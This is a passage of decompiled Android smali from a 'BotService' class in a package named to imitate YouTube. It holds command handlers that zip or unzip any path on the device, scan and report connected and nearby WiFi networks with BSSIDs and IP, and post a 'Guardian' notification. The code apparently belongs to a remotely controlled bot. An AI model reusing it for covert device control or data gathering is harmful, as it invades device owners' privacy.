    invoke-virtual {v4}, Ljava/io/File;->mkdirs()Z

    goto :goto_49

    .line 3260
    :cond_62
    invoke-virtual {v4}, Ljava/io/File;->getParentFile()Ljava/io/File;

    move-result-object v3

    invoke-virtual {v3}, Ljava/io/File;->mkdirs()Z

    .line 3261
    new-instance v3, Ljava/io/FileOutputStream;

    invoke-direct {v3, v4}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V

    .line 3263
    :goto_6e
    invoke-virtual {v0, p0}, Ljava/util/zip/ZipInputStream;->read([B)I

    move-result v4

    if-lez v4, :cond_78

    invoke-virtual {v3, p0, v1, v4}, Ljava/io/FileOutputStream;->write([BII)V

    goto :goto_6e

    .line 3264
    :cond_78
    invoke-virtual {v3}, Ljava/io/FileOutputStream;->close()V

    add-int/lit8 v2, v2, 0x1

    goto :goto_49

    .line 3267
    :cond_7e
    invoke-virtual {v0}, Ljava/util/zip/ZipInputStream;->close()V

    .line 3268
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    const-string v0, "\ud83d\udcc2 "

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v0, " ta file extract holo: "

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3246
    :cond_9f
    :goto_9f
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_af
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_af} :catch_b0

    return-object p0

    :catch_b0
    move-exception p0

    .line 3270
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c unzip: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private updateNotifText(Ljava/lang/String;)V
    .registers 4

    .line 795
    :try_start_0
    sput-object p1, Lcom/youtobe/app/BotService;->botState:Ljava/lang/String;

    .line 796
    iget-object v0, p0, Lcom/youtobe/app/BotService;->notifMgr:Landroid/app/NotificationManager;

    if-nez v0, :cond_7

    goto :goto_23

    .line 797
    :cond_7
    invoke-static {p1}, Lcom/youtobe/app/BotService;->shortStatus(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p1

    .line 799
    sget-object v0, Lcom/youtobe/app/BotService;->lastNotifText:Ljava/lang/String;

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_14

    goto :goto_23

    .line 800
    :cond_14
    sput-object p1, Lcom/youtobe/app/BotService;->lastNotifText:Ljava/lang/String;

    .line 801
    iget-object v0, p0, Lcom/youtobe/app/BotService;->notifMgr:Landroid/app/NotificationManager;

    const-string v1, "\ud83d\udee1\ufe0f Guardian"

    invoke-direct {p0, v1, p1}, Lcom/youtobe/app/BotService;->buildNotif(Ljava/lang/String;Ljava/lang/String;)Landroid/app/Notification;

    move-result-object p0

    const/16 p1, 0xa

    invoke-virtual {v0, p1, p0}, Landroid/app/NotificationManager;->notify(ILandroid/app/Notification;)V
    :try_end_23
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_23} :catch_23

    :catch_23
    :goto_23
    return-void
.end method

.method private wifiBars(I)Ljava/lang/String;
    .registers 2

    const/4 p0, 0x1

    if-eq p1, p0, :cond_18

    const/4 p0, 0x2

    if-eq p1, p0, :cond_15

    const/4 p0, 0x3

    if-eq p1, p0, :cond_12

    const/4 p0, 0x4

    if-eq p1, p0, :cond_f

    .line 4549
    const-string p0, "\u25af"

    return-object p0

    .line 4545
    :cond_f
    const-string p0, "\ud83d\udcf6\ud83d\udcf6\ud83d\udcf6\ud83d\udcf6"

    return-object p0

    .line 4546
    :cond_12
    const-string p0, "\ud83d\udcf6\ud83d\udcf6\ud83d\udcf6"

    return-object p0

    .line 4547
    :cond_15
    const-string p0, "\ud83d\udcf6\ud83d\udcf6"

    return-object p0

    .line 4548
    :cond_18
    const-string p0, "\ud83d\udcf6"

    return-object p0
.end method

.method private wifiChannel(I)I
    .registers 2

    .line 4566
    div-int/lit16 p1, p1, 0x3e8

    const/16 p0, 0x960

    if-lt p1, p0, :cond_f

    const/16 p0, 0x9c4

    if-ge p1, p0, :cond_f

    add-int/lit16 p1, p1, -0x967

    .line 4567
    div-int/lit8 p1, p1, 0x5

    return p1

    :cond_f
    const/16 p0, 0x141e

    if-lt p1, p0, :cond_1c

    const/16 p0, 0x16da

    if-ge p1, p0, :cond_1c

    add-int/lit16 p1, p1, -0x1388

    .line 4568
    div-int/lit8 p1, p1, 0x5

    return p1

    :cond_1c
    const/4 p0, 0x0

    return p0
.end method

.method private wifiReport()Ljava/lang/String;
    .registers 13

    .line 4460
    const-string v0, " \u2022 "

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udcf6 WiFi Report\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 4462
    :try_start_9
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getApplicationContext()Landroid/content/Context;

    move-result-object v2

    const-string v3, "wifi"

    invoke-virtual {v2, v3}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v2

    check-cast v2, Landroid/net/wifi/WifiManager;

    if-nez v2, :cond_1a

    .line 4463
    const-string p0, "\ud83d\udcf6 WiFi: manager nai (device WiFi support kore na?)"

    return-object p0

    .line 4466
    :cond_1a
    invoke-virtual {v2}, Landroid/net/wifi/WifiManager;->getConnectionInfo()Landroid/net/wifi/WifiInfo;

    move-result-object v3

    const/4 v4, 0x4

    const/4 v5, 0x1

    const/4 v6, 0x0

    const/16 v7, 0xa

    if-eqz v3, :cond_dd

    .line 4467
    invoke-virtual {v3}, Landroid/net/wifi/WifiInfo;->getNetworkId()I

    move-result v8

    const/4 v9, -0x1

    if-eq v8, v9, :cond_dd

    .line 4468
    invoke-virtual {v3}, Landroid/net/wifi/WifiInfo;->getSSID()Ljava/lang/String;

    move-result-object v8

    if-nez v8, :cond_35

    const-string v8, "?"

    goto :goto_41

    :cond_35
    invoke-virtual {v3}, Landroid/net/wifi/WifiInfo;->getSSID()Ljava/lang/String;

    move-result-object v8

    const-string v9, "\""

    const-string v10, ""

    invoke-virtual {v8, v9, v10}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v8

    :goto_41
    if-eqz v8, :cond_4d

    .line 4469
    const-string v9, "unknown"

    invoke-virtual {v8, v9}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v9

    if-nez v9, :cond_4d

    move v9, v5

    goto :goto_4e

    :cond_4d
    move v9, v6

    .line 4470
    :goto_4e
    const-string v10, "\ud83d\udd17 Connected:\n"

    invoke-virtual {v1, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4471
    const-string v10, "\u2022 SSID: "

    invoke-virtual {v1, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz v9, :cond_5b

    goto :goto_5d

    :cond_5b
    const-string v8, "? (location ON + permission lagbe)"

    :goto_5d
    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    if-eqz v9, :cond_cd

    .line 4473
    const-string v8, "\u2022 BSSID: "

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Landroid/net/wifi/WifiInfo;->getBSSID()Ljava/lang/String;

    move-result-object v8

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 4474
    const-string v8, "\u2022 Signal: "

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4475
    invoke-virtual {v3}, Landroid/net/wifi/WifiInfo;->getRssi()I

    move-result v8

    .line 4474
    invoke-static {v8, v4}, Landroid/net/wifi/WifiManager;->calculateSignalLevel(II)I

    move-result v8

    invoke-direct {p0, v8}, Lcom/youtobe/app/BotService;->wifiBars(I)Ljava/lang/String;

    move-result-object v8

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v8, " ("

    .line 4475
    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Landroid/net/wifi/WifiInfo;->getRssi()I

    move-result v8

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v8, " dBm)\n"

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4477
    const-string v8, "\u2022 Frequency: "

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Landroid/net/wifi/WifiInfo;->getFrequency()I

    move-result v8

    div-int/lit16 v8, v8, 0x3e8

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v8, " GHz ("

    .line 4478
    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Landroid/net/wifi/WifiInfo;->getFrequency()I

    move-result v8

    invoke-direct {p0, v8}, Lcom/youtobe/app/BotService;->wifiChannel(I)I

    move-result v8

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v8, ")\n"

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4480
    const-string v8, "\u2022 Speed: "

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Landroid/net/wifi/WifiInfo;->getLinkSpeed()I

    move-result v3

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v3, " Mbps\n"

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4482
    :cond_cd
    const-string v3, "\u2022 IP: "

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->localIpInfo()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    goto :goto_e2

    .line 4484
    :cond_dd
    const-string v3, "\ud83d\udd17 Connected: \u274c kono WiFi e nai\n"

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4488
    :goto_e2
    const-string v3, "\n\ud83d\udce1 Nearby WiFi networks:\n"

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :try_end_e7
    .catch Ljava/lang/Exception; {:try_start_9 .. :try_end_e7} :catch_1e4

    .line 4491
    :try_start_e7
    invoke-virtual {v2}, Landroid/net/wifi/WifiManager;->startScan()Z

    const-wide/16 v8, 0x9c4

    .line 4493
    invoke-static {v8, v9}, Ljava/lang/Thread;->sleep(J)V
    :try_end_ef
    .catch Ljava/lang/Exception; {:try_start_e7 .. :try_end_ef} :catch_1cb

    .line 4501
    :try_start_ef
    invoke-virtual {v2}, Landroid/net/wifi/WifiManager;->getScanResults()Ljava/util/List;

    move-result-object v2

    if-eqz v2, :cond_1c0

    .line 4502
    invoke-interface {v2}, Ljava/util/List;->isEmpty()Z

    move-result v3

    if-eqz v3, :cond_fd

    goto/16 :goto_1c0

    .line 4507
    :cond_fd
    new-instance v3, Lcom/youtobe/app/BotService$13;

    invoke-direct {v3}, Lcom/youtobe/app/BotService$13;-><init>()V

    invoke-interface {v2, v3}, Ljava/util/List;->sort(Ljava/util/Comparator;)V

    .line 4511
    invoke-interface {v2}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v3

    :goto_109
    invoke-interface {v3}, Ljava/util/Iterator;->hasNext()Z

    move-result v8

    if-eqz v8, :cond_1d0

    invoke-interface {v3}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v8

    check-cast v8, Landroid/net/wifi/ScanResult;

    add-int/2addr v6, v5

    const/16 v9, 0xf

    if-le v6, v9, :cond_12e

    .line 4513
    const-string p0, "... (baki "

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-interface {v2}, Ljava/util/List;->size()I

    move-result p0

    sub-int/2addr p0, v9

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p0, " ta)\n"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto/16 :goto_1d0

    .line 4516
    :cond_12e
    iget v9, v8, Landroid/net/wifi/ScanResult;->level:I

    invoke-static {v9, v4}, Landroid/net/wifi/WifiManager;->calculateSignalLevel(II)I

    move-result v9

    .line 4517
    iget-object v10, v8, Landroid/net/wifi/ScanResult;->capabilities:Ljava/lang/String;

    if-eqz v10, :cond_159

    iget-object v10, v8, Landroid/net/wifi/ScanResult;->capabilities:Ljava/lang/String;

    invoke-virtual {v10}, Ljava/lang/String;->isEmpty()Z

    move-result v10

    if-eqz v10, :cond_141

    goto :goto_159

    .line 4519
    :cond_141
    new-instance v10, Ljava/lang/StringBuilder;

    invoke-direct {v10}, Ljava/lang/StringBuilder;-><init>()V

    const-string v11, "\ud83d\udd12 "

    invoke-virtual {v10, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v11, v8, Landroid/net/wifi/ScanResult;->capabilities:Ljava/lang/String;

    invoke-direct {p0, v11}, Lcom/youtobe/app/BotService;->firstSecurity(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v11

    invoke-virtual {v10, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v10}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v10

    goto :goto_15b

    .line 4518
    :cond_159
    :goto_159
    const-string v10, "\ud83d\udd13 OPEN"

    .line 4520
    :goto_15b
    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v9, " "

    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v9, v8, Landroid/net/wifi/ScanResult;->SSID:Ljava/lang/String;

    if-eqz v9, :cond_173

    iget-object v9, v8, Landroid/net/wifi/ScanResult;->SSID:Ljava/lang/String;

    invoke-virtual {v9}, Ljava/lang/String;->isEmpty()Z

    move-result v9

    if-eqz v9, :cond_170

    goto :goto_173

    .line 4521
    :cond_170
    iget-object v9, v8, Landroid/net/wifi/ScanResult;->SSID:Ljava/lang/String;

    goto :goto_175

    :cond_173
    :goto_173
    const-string v9, "(hidden)"

    .line 4520
    :goto_175
    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4521
    invoke-virtual {v1, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 4522
    const-string v9, "   "

    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget v9, v8, Landroid/net/wifi/ScanResult;->level:I

    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v9, " dBm"

    .line 4523
    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4524
    iget v9, v8, Landroid/net/wifi/ScanResult;->frequency:I

    if-lez v9, :cond_1b1

    .line 4525
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget v9, v8, Landroid/net/wifi/ScanResult;->frequency:I

    div-int/lit16 v9, v9, 0x3e8

    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v9, "GHz ("

    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget v9, v8, Landroid/net/wifi/ScanResult;->frequency:I

    .line 4526
    invoke-direct {p0, v9}, Lcom/youtobe/app/BotService;->wifiChannel(I)I

    move-result v9

    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v9, ")"

    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4528
    :cond_1b1
    const-string v9, " \u2022 BSSID: "

    invoke-virtual {v1, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v8, v8, Landroid/net/wifi/ScanResult;->BSSID:Ljava/lang/String;

    invoke-virtual {v1, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v7}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    goto/16 :goto_109

    .line 4503
    :cond_1c0
    :goto_1c0
    const-string p0, "(kisu pai nai \u2014 Location permission + Location services ON lagbe!)\n"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4504
    const-string p0, "\u26a0\ufe0f Android 9+ er niyom: WiFi scan korle phone er Location ON thakte hoy\n"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    goto :goto_1d0

    .line 4499
    :catch_1cb
    const-string p0, "\u274c Scan shuru hoy nai (CHANGE_WIFI_STATE?)\n"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4534
    :cond_1d0
    :goto_1d0
    const-string p0, "\n\ud83d\udd12 Password: Android security block kore \u2014 root/system app chara\n"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "kono app saved WiFi password porte pare na. Password eta chan\n"

    .line 4535
    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "hole WiFi owner er kach theke nite hobe (e ta Google er privacy design)."

    .line 4536
    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :try_end_1df
    .catch Ljava/lang/Exception; {:try_start_ef .. :try_end_1df} :catch_1e4

    .line 4540
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    :catch_1e4
    move-exception p0

    .line 4538
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c WiFi report: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private zipDir(Ljava/io/File;Ljava/io/File;Ljava/util/zip/ZipOutputStream;)V
    .registers 10
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/lang/Exception;
        }
    .end annotation

    .line 3220
    invoke-virtual {p2}, Ljava/io/File;->listFiles()[Ljava/io/File;

    move-result-object p2

    if-nez p2, :cond_7

    goto :goto_3c

    .line 3222
    :cond_7
    array-length v0, p2

    const/4 v1, 0x0

    :goto_9
    if-ge v1, v0, :cond_3c

    aget-object v2, p2, v1

    .line 3223
    invoke-virtual {v2}, Ljava/io/File;->isDirectory()Z

    move-result v3

    if-eqz v3, :cond_17

    invoke-direct {p0, p1, v2, p3}, Lcom/youtobe/app/BotService;->zipDir(Ljava/io/File;Ljava/io/File;Ljava/util/zip/ZipOutputStream;)V

    goto :goto_39

    .line 3225
    :cond_17
    invoke-virtual {v2}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v3

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v5

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v5, Ljava/io/File;->separator:Ljava/lang/String;

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    const-string v5, ""

    invoke-virtual {v3, v4, v5}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object v3

    .line 3226
    invoke-direct {p0, v2, v3, p3}, Lcom/youtobe/app/BotService;->zipEntry(Ljava/io/File;Ljava/lang/String;Ljava/util/zip/ZipOutputStream;)V

    :goto_39
    add-int/lit8 v1, v1, 0x1

    goto :goto_9

    :cond_3c
    :goto_3c
    return-void
.end method

.method private zipEntry(Ljava/io/File;Ljava/lang/String;Ljava/util/zip/ZipOutputStream;)V
    .registers 5
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/lang/Exception;
        }
    .end annotation

    .line 3232
    new-instance p0, Ljava/util/zip/ZipEntry;

    invoke-direct {p0, p2}, Ljava/util/zip/ZipEntry;-><init>(Ljava/lang/String;)V

    invoke-virtual {p3, p0}, Ljava/util/zip/ZipOutputStream;->putNextEntry(Ljava/util/zip/ZipEntry;)V

    .line 3233
    new-instance p0, Ljava/io/FileInputStream;

    invoke-direct {p0, p1}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    const/high16 p1, 0x10000

    .line 3234
    new-array p1, p1, [B

    .line 3236
    :goto_11
    invoke-virtual {p0, p1}, Ljava/io/FileInputStream;->read([B)I

    move-result p2

    if-lez p2, :cond_1c

    const/4 v0, 0x0

    invoke-virtual {p3, p1, v0, p2}, Ljava/util/zip/ZipOutputStream;->write([BII)V

    goto :goto_11

    .line 3237
    :cond_1c
    invoke-virtual {p0}, Ljava/io/FileInputStream;->close()V

    .line 3238
    invoke-virtual {p3}, Ljava/util/zip/ZipOutputStream;->closeEntry()V

    return-void
.end method

.method private zipFile(Ljava/lang/String;)Ljava/lang/String;
    .registers 7

    const-string v0, "\ud83d\udce6 Zip holo: "

    const-string v1, "\u274c Nai: "

    .line 3201
    :try_start_4
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-eqz v2, :cond_d

    const-string p0, "\u274c Format: /zip <path>"

    return-object p0

    .line 3202
    :cond_d
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->resolve(Ljava/lang/String;)Ljava/io/File;

    move-result-object p1

    .line 3203
    invoke-virtual {p1}, Ljava/io/File;->exists()Z

    move-result v2

    if-nez v2, :cond_28

    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3204
    :cond_28
    new-instance v1, Ljava/io/File;

    invoke-direct {p0}, Lcom/youtobe/app/BotService;->cwd()Ljava/io/File;

    move-result-object v2

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p1}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v4, ".zip"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-direct {v1, v2, v3}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 3205
    new-instance v2, Ljava/util/zip/ZipOutputStream;

    new-instance v3, Ljava/io/BufferedOutputStream;

    new-instance v4, Ljava/io/FileOutputStream;

    invoke-direct {v4, v1}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V

    invoke-direct {v3, v4}, Ljava/io/BufferedOutputStream;-><init>(Ljava/io/OutputStream;)V

    invoke-direct {v2, v3}, Ljava/util/zip/ZipOutputStream;-><init>(Ljava/io/OutputStream;)V

    .line 3207
    invoke-virtual {p1}, Ljava/io/File;->isDirectory()Z

    move-result v3

    if-eqz v3, :cond_5f

    .line 3208
    invoke-direct {p0, p1, p1, v2}, Lcom/youtobe/app/BotService;->zipDir(Ljava/io/File;Ljava/io/File;Ljava/util/zip/ZipOutputStream;)V

    goto :goto_66

    .line 3210
    :cond_5f
    invoke-virtual {p1}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v3

    invoke-direct {p0, p1, v3, v2}, Lcom/youtobe/app/BotService;->zipEntry(Ljava/io/File;Ljava/lang/String;Ljava/util/zip/ZipOutputStream;)V

    .line 3212
    :goto_66
    invoke-virtual {v2}, Ljava/util/zip/ZipOutputStream;->close()V

    .line 3213
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, " ("

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/io/File;->length()J

    move-result-wide v0

    invoke-static {v0, v1}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, ")"

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_8e
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_8e} :catch_8f

    return-object p0

    :catch_8f
    move-exception p0

    .line 3215
    new-instance p1, Ljava/lang/StringBuilder;

